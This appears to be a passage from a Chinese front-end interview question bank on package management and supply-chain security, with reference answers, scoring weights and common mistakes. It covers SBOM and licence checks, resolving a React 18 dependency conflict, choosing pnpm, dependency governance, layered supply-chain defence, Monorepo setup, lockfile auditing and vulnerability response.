CI 示例（license-checker）：

```bash
npx license-checker --onlyAllow 'MIT;Apache-2.0;BSD-3-Clause;ISC' --json > licenses.json
```

### 与供应链安全结合

- SBOM + CVE 数据库：快速定位受影响组件。
- SBOM + Provenance：追溯每个组件的构建来源。
- 法规要求：美国 EO 14028、欧盟 CRA 要求关键软件提供 SBOM。

**评分维度**：
- 能解释 SBOM 概念和三种格式（25%）
- 能生成前端 SBOM 的命令/工具（25%）
- 能分析常见许可证风险等级（25%）
- 能设计 CI 合规检查流程（25%）

**常见错误**：
- 认为 SBOM 只是安全团队的事，和前端无关。
- 只扫描 direct dependencies，忽略 transitive dependencies。
- 认为 MIT 和 GPL 没有区别。

**延伸追问**：
- 如果某个依赖是 GPL，但只是构建工具（devDependency），是否也需要规避？
- 如何确保 SBOM 随每次发布自动更新？

**相关题目**：
- [FB-23-SE-P-018 Sigstore 与 Provenance](#FB-23-SE-P-018)
- [FB-23-SD-R-030 构建产物 SBOM 与可追溯体系](#FB-23-SD-R-030)

**参考资源**：
- [SPDX 官方](https://spdx.dev/)
- [CycloneDX 官方](https://cyclonedx.org/)
- [npm Docs - npm sbom](https://docs.npmjs.com/cli/v10/commands/npm-sbom)

**口头回答版**：
> SBOM 就是软件物料清单，列出项目用了哪些组件、什么版本、什么许可证、从哪里来。主流格式有 SPDX、CycloneDX、SWID。前端可以用 npm sbom、@cyclonedx/cyclonedx-npm 或 pnpm sbom 生成。许可证合规要区分 MIT/Apache 这些宽松的，和 GPL/AGPL 这些 copyleft 的高风险。CI 里可以用 license-checker 扫描并阻断高风险许可证。SBOM 还能和 CVE、Provenance 结合，做漏洞定位和来源追溯。

---

<a id="FB-23-CA-P-022"></a>
### FB-23-CA-P-022：分析一个依赖版本冲突场景

**题型**：代码分析题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：版本冲突、peerDependencies、依赖解析、实战分析
**出现频率**：中频
**预计回答时长**：5-10 分钟

**题目描述**：
某项目 `package.json` 如下：

```json
{
  "dependencies": {
    "react": "^17.0.2",
    "react-router-dom": "^5.3.0",
    "@company/ui-kit": "^1.0.0"
  }
}
```

其中 `@company/ui-kit` 的 `peerDependencies` 声明为 `react: ">=16.8.0 <18.0.0"`。现在项目想升级到 React 18，但 `react-router-dom@5` 只支持 React 17，而 `@company/ui-kit@1` 的 peer range 也不包含 18。请分析冲突并给出升级方案。

**参考答案**：

### 冲突分析

1. **React 18 与 react-router-dom@5 冲突**：`react-router-dom@5` 依赖 `react@^16 || ^17`，React 18 不在范围内。
2. **React 18 与 @company/ui-kit@1 冲突**：peer range `<18.0.0` 明确排除 18。
3. 同时存在**传递依赖版本冲突**和**peerDependencies 不兼容**。

### 升级方案

**方案 A：统一升级（推荐）**

1. 升级 `react-router-dom` 到 v6（支持 React 18）。

```bash
npm install react@18 react-dom@18 react-router-dom@6
```

2. 升级 `@company/ui-kit` 到 v2（假设已支持 React 18）。

```bash
npm install @company/ui-kit@2
```

3. 处理 `react-router-dom` v5 到 v6 的 breaking changes：
   - `Switch` 改为 `Routes`。
   - `useHistory()` 改为 `useNavigate()`。
   - `Route component={X}` 改为 `Route element={X}`。

**方案 B：渐进升级（大型项目）**

1. 先升级 `@company/ui-kit` 到支持 React 17/18 双版本的过渡版本。
2. 将 `react-router-dom` 替换为兼容 React 18 的版本，或局部使用 `BrowserRouter` 包装。
3. 如果路由代码量大，可引入兼容层或分模块迁移。

**方案 C：使用 overrides 强制统一（临时方案）**

```json
{
  "overrides": {
    "react": "18.2.0",
    "react-dom": "18.2.0"
  }
}
```

风险：

- `react-router-dom@5` 在 React 18 下可能运行异常（如 Strict Mode 行为变化）。
- `@company/ui-kit@1` 可能调用已废弃 API。
- 只适用于临时验证，不建议长期生产使用。

### 决策建议

- 小型项目：直接走方案 A，统一升级。
- 大型项目：制定分阶段升级计划，先升级无冲突依赖，再处理路由和 UI 库。
- 所有方案都需要完整回归测试，特别是 React 18 的并发特性和 Strict Mode。

**评分维度**：
- 能准确找出两个冲突点（30%）
- 能给出至少两种可行升级方案（35%）
- 能分析各方案的风险（25%）
- 能提到 React 18 相关兼容性问题（10%）

**常见错误**：
- 直接用 `--legacy-peer-deps` 忽略冲突，不解决根本问题。
- 只升级 React，不升级依赖它的库。
- 忽略 `react-router-dom` v5 到 v6 的大量 breaking changes。

**延伸追问**：
- 如果 `@company/ui-kit` 是公司内部库，你会如何协调它支持 React 18？
- React 18 的 Strict Mode 在 v17 和 v18 下对组件挂载有什么差异？

**相关题目**：
- [FB-23-CO-P-019 依赖地狱与版本冲突](#FB-23-CO-P-019)
- [FB-23-CO-A-009 依赖解析与 deduplication](#FB-23-CO-A-009)

**参考资源**：
- [React 18 Upgrade Guide](https://react.dev/blog/2022/03/08/react-18-upgrade-guide)
- [React Router v5 to v6 Migration](https://reactrouter.com/en/main/upgrading/v5)

**口头回答版**：
> 这个场景有两个冲突：react-router-dom@5 只支持 React 17，想升 18 必须升 v6；@company/ui-kit@1 的 peerDependencies 也不包含 React 18，需要升到 v2。推荐方案是统一升级 react、react-dom、react-router-dom 和 ui-kit，但要注意 react-router-dom v5 到 v6 有很多 breaking changes，比如 Switch 改 Routes、useHistory 改 useNavigate。大型项目可以分阶段升。临时可以用 overrides 强制统一，但风险很大，可能运行异常，不建议长期用。

---

<a id="FB-23-CP-P-023"></a>
### FB-23-CP-P-023：如何为一个团队选择包管理器？请给出决策矩阵。

**题型**：综合开放题
**难度**：🔴 深入
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包管理器选型、pnpm、yarn、npm、决策矩阵
**出现频率**：中频
**预计回答时长**：8-15 分钟

**题目描述**：
假设你要为一个 50 人规模的前端团队选择包管理器，请给出选型决策矩阵，并说明在不同场景下推荐 npm、yarn Classic、yarn Berry PnP 还是 pnpm。

**参考答案**：

### 选型维度

| 维度 | 权重 | 说明 |
|------|------|------|
| 安装速度 | 20% | CI 和本地开发效率 |
| 磁盘占用 | 15% | 多项目/Monorepo 场景 |
| 幽灵依赖控制 | 20% | 代码可维护性与安全性 |
| 生态兼容性 | 20% | 与现有工具链、IDE、CI 的适配 |
| Monorepo 支持 | 15% | workspace、过滤、远程缓存 |
| 安全特性 | 10% | audit、provenance、签名 |

### 场景推荐

| 场景 | 推荐 | 理由 |
|------|------|------|
| 小型单仓库、传统 SPA | npm / yarn Classic | 兼容性好，团队学习成本低 |
| 大型 Monorepo、组件库 | pnpm | 省磁盘、无幽灵依赖、workspace 优秀 |
| 追求极致去重、可控依赖图 | yarn Berry PnP | 无 node_modules 复制，严格可控 |
| 已有 yarn Classic 工具链 | yarn Berry + nodeLinker | 渐进迁移，保留部分兼容性 |
| 企业内部需严格审计 | pnpm + 私有 registry | 依赖隔离 + SBOM + audit |

### 50 人团队建议

推荐 **pnpm**，原因：

1. **Monorepo 友好**：workspace、`workspace:` 协议、`--filter` 过滤、依赖隔离。
2. **节省磁盘**：50 人共享同一份全局 store，尤其本地多项目开发优势明显。
3. **杜绝幽灵依赖**：新员工不容易误引未声明依赖。
4. **速度快**：hard link 安装和 CI 缓存复用都快。
5. **兼容性好**：对常见前端工具链支持良好，必要时可 `shamefully-hoist`。

### 迁移步骤

1. 评估现有 `package-lock.json` / `yarn.lock` 的依赖复杂度。
2. 选择试点项目，生成 `pnpm-lock.yaml` 并跑通 CI。
3. 处理 `postinstall`、`.npmrc`、husky 等差异。
4. 更新内部文档和脚手架模板。
5. 逐步推广到全团队，保留 npm/yarn 作为 fallback 一段时间。

### 风险控制

- 迁移初期可能遇到 `.bin` 路径、peerDependencies 警告等问题。
- 建议制定统一的 `.npmrc`、CI 脚本、IDE 配置。
- 对关键项目做全量回归测试后再切换。

**评分维度**：
- 能列出至少 5 个选型维度并合理赋权（30%）
- 能针对不同场景给出推荐并说明理由（30%）
- 能给出 50 人团队的具体推荐和迁移步骤（25%）
- 能提到风险控制（15%）

**常见错误**：
- 只看安装速度，忽略兼容性和团队学习成本。
- 盲目追求新技术，不考虑迁移风险。
- 不做试点就全团队切换。

**延伸追问**：
- 如果团队里有大量依赖 yarn Berry PnP 不兼容的工具，怎么办？
- 选型后如何确保所有人本地和 CI 使用同一版本？

**相关题目**：
- [FB-23-CO-B-001 npm/yarn/pnpm 区别](#FB-23-CO-B-001)
- [FB-23-CO-A-010 node_modules 结构差异](#FB-23-CO-A-010)

**参考资源**：
- [pnpm - Motivation](https://pnpm.io/motivation)
- [Yarn - Migration](https://yarnpkg.com/migration)

**口头回答版**：
> 选型要从安装速度、磁盘占用、幽灵依赖控制、生态兼容性、Monorepo 支持、安全特性几个维度看。小型项目 npm 或 yarn Classic 就行；大型 Monorepo 我推荐 pnpm，因为它省磁盘、没幽灵依赖、workspace 做得很好、对常见工具链兼容也不错。50 人团队我会先用试点项目验证，再逐步推广。迁移时要注意 postinstall、.npmrc、peerDependencies 的差异，关键项目要做全量回归测试。


---

## 架构题（64 道）{#architect}

<a id="FB-23-SD-R-024"></a>
### FB-23-SD-R-024：如何设计企业级前端依赖治理体系？

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：依赖治理、治理体系、标准化、工具链
**出现频率**：高频
**预计回答时长**：15-30 分钟

**题目描述**：
请设计一个企业级前端依赖治理体系，覆盖依赖准入、版本管理、安全审计、许可证合规、 Monorepo 规范、CI 集成等环节。

**参考答案**：

### 体系目标

1. **可见**：所有依赖可追溯，知道谁在用、为什么用、版本是什么。
2. **可控**：新增依赖需审批，核心框架版本统一。
3. **可信**：所有依赖经过安全扫描、许可证检查、来源验证。
4. **可持续**：定期清理、自动升级、技术债可控。

### 架构分层

```text
┌─────────────────────────────────────┐
│  治理平台（Dashboard + Policy Engine）  │
├─────────────────────────────────────┤
│  工具链层：scaffold / CLI / lint      │
├─────────────────────────────────────┤
│  私有 Registry + 缓存代理             │
├─────────────────────────────────────┤
│  CI/CD：安装 → 扫描 → 构建 → 发布     │
├─────────────────────────────────────┤
│  项目仓库：Monorepo / 多仓库           │
└─────────────────────────────────────┘
```

### 关键环节设计

**1. 依赖准入**

- 建立内部依赖白名单，新增依赖需提交 RFC。
- 评估维度：体积、维护活跃度、许可证、安全风险、社区规模。
- 使用内部脚手架限制可安装包范围。

**2. 版本管理**

- 核心框架（React/Vue/Node）由架构组统一指定版本。
- Monorepo 中使用 `catalog:` 或根 `package.json` 统一公共依赖版本。
- 使用 Dependabot/Renovate 自动提交升级 PR，但需人工合并。

**3. 安全审计**

- CI 中运行 `npm audit` / `pnpm audit` / Snyk，设置阈值阻断。
- 对关键依赖启用 provenance / signature 验证。
- 建立漏洞响应 SLA：critical 24 小时、high 7 天。

**4. 许可证合规**

- CI 中扫描所有依赖许可证，拒绝 GPL/AGPL/SSPL 等高风险许可。
- 生成 SBOM 随版本归档。

**5. Monorepo 规范**

- 统一包管理器（如 pnpm）。
- 强制 `workspace:` 协议引用本地子包。
- 子包必须声明清晰的 `peerDependencies` 和 `sideEffects`。

**6. CI 集成**

```yaml
steps:
  - install --frozen-lockfile
  - run: pnpm audit --audit-level high
  - run: pnpm license-check
  - run: pnpm run test
  - run: pnpm run build
  - run: pnpm run sbom:generate
```

### 度量指标

- 依赖总数、直接依赖数、过时依赖数。
- 漏洞数量及修复率。
- 高风险许可证数量。
- 幽灵依赖数量。
- 平均升级周期。

**评分维度**：
- 能覆盖准入、版本、安全、许可证、Monorepo、CI 六个环节（40%）
- 能画出/描述治理体系架构（25%）
- 能给出可落地的流程和工具（25%）
- 能提出度量指标（10%）

**常见错误**：
- 只关注安全审计，忽略版本管理和准入控制。
- 治理流程太复杂，导致开发者抵触。
- 没有度量指标，无法评估治理效果。

**延伸追问**：
- 如何平衡治理严格度与开发效率？
- 如果业务方坚持使用一个高风险依赖，你怎么办？

**相关题目**：
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)
- [FB-23-CP-R-028 大前端团队包管理标准化](#FB-23-CP-R-028)

**参考资源**：
- [OpenSSF Scorecard](https://github.com/ossf/scorecard)
- [SLSA 框架](https://slsa.dev/)

**口头回答版**：
> 企业级依赖治理要让依赖可见、可控、可信、可持续。分层设计上，底层是项目仓库和 CI/CD，中间是私有 registry 和缓存代理，上层是治理平台和策略引擎。关键环节包括：新增依赖准入审批、核心框架版本统一、CI 安全审计与许可证检查、Monorepo 规范、SBOM 归档。度量指标有过时依赖数、漏洞修复率、高风险许可证数、幽灵依赖数等。要注意流程不能太重，否则开发者会抵触。

---

<a id="FB-23-SD-R-025"></a>
### FB-23-SD-R-025：如何设计前端供应链安全防御体系？

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：supply-chain-security、防御体系、零信任、纵深防御
**出现频率**：高频
**预计回答时长**：15-30 分钟

**题目描述**：
请设计一套覆盖开发者、CI、Registry、运行时四个层面的前端供应链安全防御体系，重点说明如何防范 typosquatting、恶意包、账号盗用和构建篡改。

**参考答案**：

### 防御纵深

```text
┌─────────────────────────────────────────┐
│  Layer 4: 运行时隔离                      │
│  最小权限、只读文件系统、网络白名单          │
├─────────────────────────────────────────┤
│  Layer 3: CI/CD 安全                      │
│  签名验证、SBOM、不可变构建、审计日志         │
├─────────────────────────────────────────┤
│  Layer 2: Registry / 依赖源               │
│  私有 registry、缓存代理、白名单、签名        │
├─────────────────────────────────────────┤
│  Layer 1: 开发者与准入                      │
│  依赖审批、IDE 插件、typosquatting 检测      │
└─────────────────────────────────────────┘
```

### Layer 1：开发者与准入

- **依赖审批**：新增依赖需提交申请，说明用途、体积、许可证、安全风险。
- **名称检查**：使用 typosquatting 检测工具，防止拼写错误安装恶意包。
- **IDE 插件**：实时提示未在允许列表中的依赖。
- **安全培训**：定期普及供应链攻击案例。

### Layer 2：Registry / 依赖源

- **私有 Registry**：所有安装必须经过公司 Verdaccio / Artifactory。
- **白名单**：只允许安装审批过的公共包。
- **缓存与签名**：缓存 tarball 并验证 integrity 和 provenance。
- **Namespace 保护**：内部包强制使用 `@company/` scope。

### Layer 3：CI/CD 安全

- **禁用脚本安装**：`pnpm install --ignore-scripts` 或 CI 环境变量。
- **lockfile 校验**：`--frozen-lockfile`，禁止 CI 修改 lockfile。
- **签名验证**：`npm audit signatures` 验证 provenance。
- **SBOM 生成**：每次构建生成并归档 SBOM。
- **不可变构建**：固定构建镜像、Node 版本、包管理器版本。

### Layer 4：运行时隔离

- 容器以非 root 运行。
- node_modules 只读，禁止运行时修改。
- 网络出口白名单，限制异常外联。
- 使用 CSP、Subresource Integrity 保护前端静态资源。

### 应急响应

1. 发现恶意包后立即从 registry、缓存、产物中移除。
2. 扫描所有项目是否受影响。
3. 回滚到安全版本并重新构建。
4. 复盘并更新防御规则。

**评分维度**：
- 能按四层/多层面设计防御体系（35%）
- 能针对 typosquatting、恶意包、账号盗用给出具体措施（30%）
- 能说明 CI/CD 中的关键安全控制点（20%）
- 能给出应急响应流程（15%）

**常见错误**：
- 只关注某一个层面（如只审计不控制 registry）。
- 认为运行时不需要隔离，只要依赖安全就行。
- 忽略开发者层面的安全教育和审批。

**延伸追问**：
- 如果攻击者通过合法的 CI 工作流注入了恶意代码，如何检测？
- 零信任架构在供应链安全中如何落地？

**相关题目**：
- [FB-23-SE-A-013 供应链攻击常见手段](#FB-23-SE-A-013)
- [FB-23-SE-P-018 Sigstore 与 Provenance](#FB-23-SE-P-018)

**参考资源**：
- [OWASP - Software Supply Chain Integrity](https://owasp.org/www-project-software-supply-chain-integrity/)
- [Google SLSA](https://slsa.dev/)

**口头回答版**：
> 供应链安全要分层防御。开发者层做依赖审批、typosquatting 检测、安全培训；Registry 层用私有 registry、白名单、缓存和签名验证；CI/CD 层禁用 postinstall、校验 lockfile、验证 provenance、生成 SBOM；运行时层做最小权限、只读 node_modules、网络白名单。应急响应发现恶意包要立刻移除、扫描、回滚、复盘。不能只在某一层做安全，要纵深防御。

---

<a id="FB-23-SC-R-026"></a>
### FB-23-SC-R-026：从 0 开始设计一个 Monorepo 包管理方案

**题型**：场景设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：Monorepo、workspace、包管理方案、架构设计
**出现频率**：高频
**预计回答时长**：15-30 分钟

**题目描述**：
假设公司要启动一个前端 Monorepo，包含 5 个业务应用、10 个共享包、3 个工具库。请从包管理器选择、目录结构、依赖策略、发布流程、CI 设计五个方面给出完整方案。

**参考答案**：

### 1. 包管理器选择

推荐 **pnpm**，理由：

- workspace 支持优秀，`workspace:` 协议简化本地引用。
- 严格依赖树，避免幽灵依赖，适合多子包协作。
- 全局 store 节省磁盘，CI 缓存快。
- `--filter` 支持精确构建子集。

### 2. 目录结构

```text
monorepo/
├── apps/
│   ├── app-a/
│   ├── app-b/
│   └── ...
├── packages/
│   ├── ui-kit/
│   ├── utils/
│   ├── hooks/
│   ├── api-client/
│   └── ...
├── tools/
│   ├── eslint-config/
│   ├── ts-config/
│   └── cli/
├── pnpm-workspace.yaml
├── pnpm-lock.yaml
├── turbo.json
└── package.json
```

### 3. 依赖策略

- **公共运行时依赖**（如 React、lodash）统一在根 `package.json` 管理，子包用 `catalog:` 或固定版本。
- **子包之间引用**使用 `workspace:*`。
- **peerDependencies**：共享库（如 ui-kit）把 React 声明为 peer，避免多版本。
- **禁止跨子包直接引用未声明依赖**，通过 ESLint `no-extraneous-dependencies` 检测。

### 4. 发布流程

- 使用 **Changesets** 管理版本和 changelog：

```bash
pnpm changeset add     # 开发者添加变更集
pnpm changeset version # 自动 bump 版本
pnpm changeset publish # 发布到 registry
```

- 发布前跑单元测试、构建、类型检查。
- 发布后打 tag、写 release note。

### 5. CI 设计

```yaml
jobs:
  install:
    steps:
      - uses: actions/checkout@v4
      - uses: pnpm/action-setup@v2
      - uses: actions/setup-node@v4
        with:
          cache: 'pnpm'
      - run: pnpm install --frozen-lockfile

  lint-and-test:
    needs: install
    run: pnpm -r run lint test

  build:
    needs: install
    run: pnpm turbo run build --filter=...[HEAD^1]

  publish:
    if: github.ref == 'refs/heads/main'
    run: pnpm changeset publish
```

### 额外考虑

- **远程缓存**：接入 Turborepo Remote Cache，加速 CI 构建。
- **依赖隔离**：对 ui-kit 等共享包做独立测试，避免循环依赖。
- **文档站点**：每个共享包配套 README 和 Storybook/Demo。

**评分维度**：
- 能合理选择包管理器并说明理由（15%）
- 能设计清晰的目录结构（20%）
- 能制定依赖策略和版本管理规则（25%）
- 能设计发布流程（20%）
- 能给出 CI 方案和优化手段（20%）

**常见错误**：
- 目录结构按团队而不是按应用/包划分，导致耦合。
- 子包之间随意引用，不通过 workspace 协议。
- 没有版本管理工具，靠手动改版本号。
- CI 不做增量构建，每次都全量。

**延伸追问**：
- 如果某个共享包被 5 个应用依赖，它的 breaking change 如何协调升级？
- Turborepo 的 pipeline 和 pnpm workspace 有什么关系？

**相关题目**：
- [FB-23-EN-A-011 Monorepo workspace](#FB-23-EN-A-011)
- [FB-23-SD-R-024 企业级依赖治理](#FB-23-SD-R-024)

**参考资源**：
- [pnpm - Workspaces](https://pnpm.io/workspaces)
- [Changesets](https://github.com/changesets/changesets)
- [Turborepo](https://turbo.build/repo)

**口头回答版**：
> 我会选 pnpm 做 Monorepo 包管理器。目录分 apps、packages、tools，packages 放共享库，apps 放业务应用。依赖策略上，公共运行时依赖统一版本，子包之间用 workspace:* 引用，共享库把 React 这类宿主依赖声明为 peerDependencies。发布用 Changesets 管版本和 changelog。CI 里用 frozen-lockfile 安装，用 Turborepo 做增量构建和远程缓存。还要配 ESLint 禁止幽灵依赖，每个共享包要有独立测试和文档。

---

<a id="FB-23-SD-R-027"></a>
### FB-23-SD-R-027：如何设计 lockfile 安全审计与自动化修复平台？

**题型**：系统设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：lockfile、安全审计、自动化修复、平台设计
**出现频率**：中频
**预计回答时长**：15-30 分钟

**题目描述**：
请设计一个面向企业的 lockfile 安全审计与自动化修复平台，能够接入多个项目、扫描 lockfile 中的漏洞、检测异常依赖、自动生成修复 PR。

**参考答案**：

### 平台目标

- 自动发现所有项目的依赖漏洞。
- 检测 lockfile 异常（integrity 缺失、可疑 resolved URL、未声明依赖）。
- 自动生成并验证修复 PR。
- 提供可视化报表和告警。

### 系统架构

```text
┌─────────────────────────────────────────┐
│  Web Dashboard / 告警通知                 │
├─────────────────────────────────────────┤
│  API Service：项目注册、扫描调度、策略管理   │
├─────────────────────────────────────────┤
│  Scan Workers：                           │
│  - SCA 扫描（OSV/Snyk/npm advisory）       │
│  - Lockfile 结构校验                       │
│  - 许可证扫描                              │
│  - 签名验证                                │
├─────────────────────────────────────────┤
│  Data Store：漏洞库、扫描结果、SBOM         │
├─────────────────────────────────────────┤
│  Integration：GitHub/GitLab / CI / Registry│
└─────────────────────────────────────────┘
```

### 核心功能

**1. 项目接入**

- 通过 GitHub App / GitLab Webhook 自动发现仓库。
- 支持 npm/yarn/pnpm 三种 lockfile。

**2. 扫描引擎**

- 解析 lockfile，提取依赖名、版本、resolved URL、integrity。
- 对接 OSV、Snyk、npm advisory 查询 CVE。
- 检测 integrity 是否缺失或格式异常。
- 检查 resolved URL 是否来自可信 registry。

**3. 修复策略**

| 漏洞等级 | 自动修复 | 人工确认 |
|----------|---------|---------|
| critical | 自动 bump patch 版本，生成 PR | 合并前人工 review |
| high | 生成 PR，推荐升级方案 | 人工合并 |
| moderate/low | 报告，定期批量处理 | 按计划处理 |

**4. 修复验证**

- PR 触发 CI：安装 → 测试 → 构建 → 扫描验证。
- 如果修复引入 breaking change，标记为需人工处理。

**5. 异常检测**

- 新增依赖不在白名单，自动告警。
- lockfile 中 resolved URL 指向非官方 registry。
- integrity 与 registry 返回不一致。

### 关键技术点

- **增量扫描**：只扫描 lockfile diff 部分，提高效率。
- **冲突解决**：自动 rebase PR，处理 lockfile 冲突。
- **策略引擎**：支持按项目/团队配置不同阈值和白名单。
- **SBOM 关联**：把每次扫描结果与 SBOM 绑定，便于追溯。

### 落地方案

- 阶段一：接入核心项目，只做扫描和报表。
- 阶段二：加入自动 PR 能力，处理 patch 级漏洞。
- 阶段三：接入 CI 阻断和策略引擎，实现全自动化。

**评分维度**：
- 能设计清晰的平台架构（30%）
- 能说明扫描引擎和修复策略（30%）
- 能提到异常检测和验证流程（20%）
- 能给出分阶段落地方案（20%）

**常见错误**：
- 一开始就追求全自动化，忽略误报和 breaking change 风险。
- 只做漏洞扫描，不做 lockfile 结构校验。
- 没有与现有 CI/Git 流程集成。

**延伸追问**：
- 自动修复 PR 如何避免把 high 危漏洞的升级带到 production？
- 如果扫描结果误报很多，如何降低噪音？

**相关题目**：
- [FB-23-CO-B-008 npm audit](#FB-23-CO-B-008)
- [FB-23-SD-R-025 供应链安全防御体系](#FB-23-SD-R-025)

**参考资源**：
- [OSV Schema](https://ossf.github.io/osv-schema/)
- [Snyk Open Source](https://snyk.io/product/open-source-security-management/)

**口头回答版**：
> 这个平台要接 GitHub/GitLab 自动发现仓库，扫描 npm/yarn/pnpm 的 lockfile。扫描引擎要查 CVE、校验 integrity、检查 resolved URL 是否可信。对不同等级漏洞分级处理：critical 自动 bump patch 并生成 PR，high 生成 PR 等人工合并，低危定期批量处理。修复 PR 要走 CI 验证，防止引入 breaking change。还要做异常检测，比如新增未审批依赖、integrity 异常。建议分阶段落地，先做扫描报表，再做自动 PR，最后接入 CI 阻断。

---

<a id="FB-23-CP-R-028"></a>
### FB-23-CP-R-028：大前端团队如何进行包管理标准化与工具链建设？

**题型**：综合开放题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包管理标准化、工具链、前端工程化、团队协作
**出现频率**：高频
**预计回答时长**：15-30 分钟

**题目描述**：
请为大前端团队（Web、小程序、RN、Node BFF）设计一套包管理标准化与工具链建设方案，包括统一包管理器、共享包规范、发布流程、安全与性能治理。

**参考答案**：

### 1. 统一包管理器

- 全团队使用 **pnpm**，制定统一版本（如 v8）。
- 通过 `.npmrc` 统一配置：

```ini
shamefully-hoist=false
strict-peer-dependencies=false
registry=https://registry.company.com/
```

- 开发环境使用 Corepack 锁定包管理器版本：

```json
{
  "packageManager": "pnpm@8.15.0"
}
```

### 2. 目录与命名规范

- 共享包统一使用 `@company/` scope。
- 按功能域划分：

```text
packages/
├── @company/ui-kit/        # UI 组件
├── @company/hooks/         # 通用 Hooks
├── @company/utils/         # 工具函数
├── @company/api-client/    # BFF/API
├── @company/rn-bridge/     # RN 桥接
└── @company/miniapp-sdk/   # 小程序 SDK
```

### 3. 共享包开发规范

- 必须同时输出 ESM 和 CJS（`"module"`、`"main"`、`"exports"`）。
- 声明 `sideEffects`，便于 tree-shaking。
- 共享库核心依赖声明为 `peerDependencies`。
- 必须包含 README、类型定义、单元测试。

### 4. 发布流程

- 使用 Changesets 管理版本和 changelog。
- CI 自动执行：lint → test → build → publish → tag。
- 发布后通知相关团队，更新内部文档。

### 5. 安全与性能治理

- 安全：私有 registry、依赖白名单、CI audit、provenance 验证。
- 性能：体积门禁、tree-shaking 检查、重复依赖检测。
- 治理平台：统一看板展示各项目依赖健康度。

### 6. 跨栈适配

- Web/RN/小程序共享包需注意运行环境差异，使用条件导出：

```json
{
  "exports": {
    ".": {
      "node": "./dist/index.cjs",
      "browser": "./dist/index.esm.js",
      "react-native": "./dist/index.rn.js",
      "default": "./dist/index.esm.js"
    }
  }
}
```

### 7. 工具链支持

- 内部 CLI：创建共享包、检查依赖合规、一键升级。
- IDE 插件：提示未声明依赖、包体积、许可证风险。
- 文档站点：统一展示所有共享包 API 和示例。

**评分维度**：
- 能统一包管理器并说明理由（15%）
- 能设计共享包规范和目录结构（20%）
- 能制定发布流程（20%）
- 能覆盖安全、性能、跨栈适配（30%）
- 能提到工具链和治理平台（15%）

**常见错误**：
- 每个项目各自为政，使用不同包管理器。
- 共享包输出格式不统一，导致 tree-shaking 失效。
- 忽略 RN/小程序的运行时差异。
- 没有统一的依赖审批和审计机制。

**延伸追问**：
- 如果某个业务方坚持在 RN 项目用 yarn Berry PnP，你怎么协调？
- 跨栈共享包如何做好运行时兼容性测试？

**相关题目**：
- [FB-23-SD-R-024 企业级依赖治理](#FB-23-SD-R-024)
- [FB-23-SC-R-026 从 0 设计 Monorepo](#FB-23-SC-R-026)

**参考资源**：
- [Corepack](https://nodejs.org/api/corepack.html)
- [Node.js - Conditional Exports](https://nodejs.org/api/packages.html#conditional-exports)

**口头回答版**：
> 大前端团队我会统一用 pnpm，通过 packageManager 字段和 Corepack 锁定版本。共享包统一 @company/ scope，按功能域划分，必须输出 ESM/CJS、声明 sideEffects、写 README 和测试。发布用 Changesets 管版本和 changelog。安全和性能上要走私有 registry、依赖白名单、CI audit、体积门禁、tree-shaking 检查。跨栈共享包要用条件导出区分 browser、node、react-native。还要做内部 CLI、IDE 插件和治理平台，让全团队能统一看依赖健康度。

---

<a id="FB-23-SC-R-029"></a>
### FB-23-SC-R-029：设计一个依赖漏洞应急响应流程

**题型**：场景设计题
**难度**：⚫ 架构
**岗位层级**：架构师
**面试知识域**：23 包管理与供应链安全
**标签**：应急响应、漏洞修复、供应链安全、SLA
**出现频率**：中频
**预计回答时长**：15-30 分钟

**题目描述**：
假设团队使用的某个流行依赖被发现 critical 级别漏洞，且已有公开利用方式。请设计一个从前线告警到修复闭环的应急响应流程。

**参考答案**：

### 响应流程

```text
告警触发
   │
   ▼
漏洞确认与影响评估
   │
   ▼
临时缓解措施
   │
   ▼
修复方案制定与验证
   │
   ▼
全量修复与发布
   │
   ▼
事后复盘与改进
```

### 1. 告警触发

- 来源：Dependabot、Snyk、npm audit、内部扫描平台、社区通报。
- 建立统一告警通道：企业微信/钉钉/Slack + 邮件 + PagerDuty。

### 2. 漏洞确认与影响评估

- 确认漏洞真实性：查看 CVE、advisory、PoC、官方公告。
- 评估影响范围：
  - 哪些项目/仓库使用了该依赖？
  - 是否在生产代码路径中被调用？
  - 受影响版本范围。
- 定级：critical/high/moderate/low，对应不同 SLA。

### 3. 临时缓解措施

- 如果漏洞在 devDependency 且不影响产物，可标记延后处理。
- 如果影响运行时：
  - 在 WAF/CDN/边缘节点加规则拦截已知利用模式。
  - 回滚到安全版本。
  - 临时禁用相关功能模块。
- 如果依赖包被投毒，立即从 registry 和缓存中移除。

### 4. 修复方案制定与验证

- **自动修复**：`npm audit fix`、 Dependabot PR，适用于 patch/minor 升级。
- **手动修复**：升级 major 版本、替换依赖、自行打补丁。
- **验证**：
  - 跑全量单元测试、集成测试、E2E。
  - 检查产物体积和性能回归。
  - 在 staging 环境验证。

### 5. 全量修复与发布

- 按项目优先级分批修复：核心交易系统优先，内部工具延后。
- 发布时生成新的 lockfile 和 SBOM。
- 通知相关团队和上层业务方。

### 6. 事后复盘与改进

- 记录漏洞发现时间、修复时间、影响范围。
- 分析为什么该漏洞能进入生产（准入缺失、扫描遗漏、未升级）。
- 更新依赖白名单、扫描规则、SLA。
- 定期开展红蓝演练。

### SLA 建议

| 等级 | 确认时间 | 修复时间 |
|------|---------|---------|
| critical | 1 小时 | 24 小时 |
| high | 4 小时 | 7 天 |
| moderate | 1 天 | 30 天 |
| low | 1 周 | 90 天 |

**评分维度**：
- 能设计完整的响应流程（30%）
- 能区分不同漏洞等级和 SLA（20%）
- 能给出临时缓解和修复验证手段（25%）
- 能提到事后复盘和机制改进（25%）

**常见错误**：
- 直接升级所有依赖，不做影响评估。
- 忽略临时缓解，等修复完成才行动。
- 没有事后复盘，同样漏洞反复出现。
- 不区分 devDependency 和 production dependency。

**延伸追问**：
- 如果漏洞依赖是 transitive dependency（间接依赖），如何快速定位并修复？
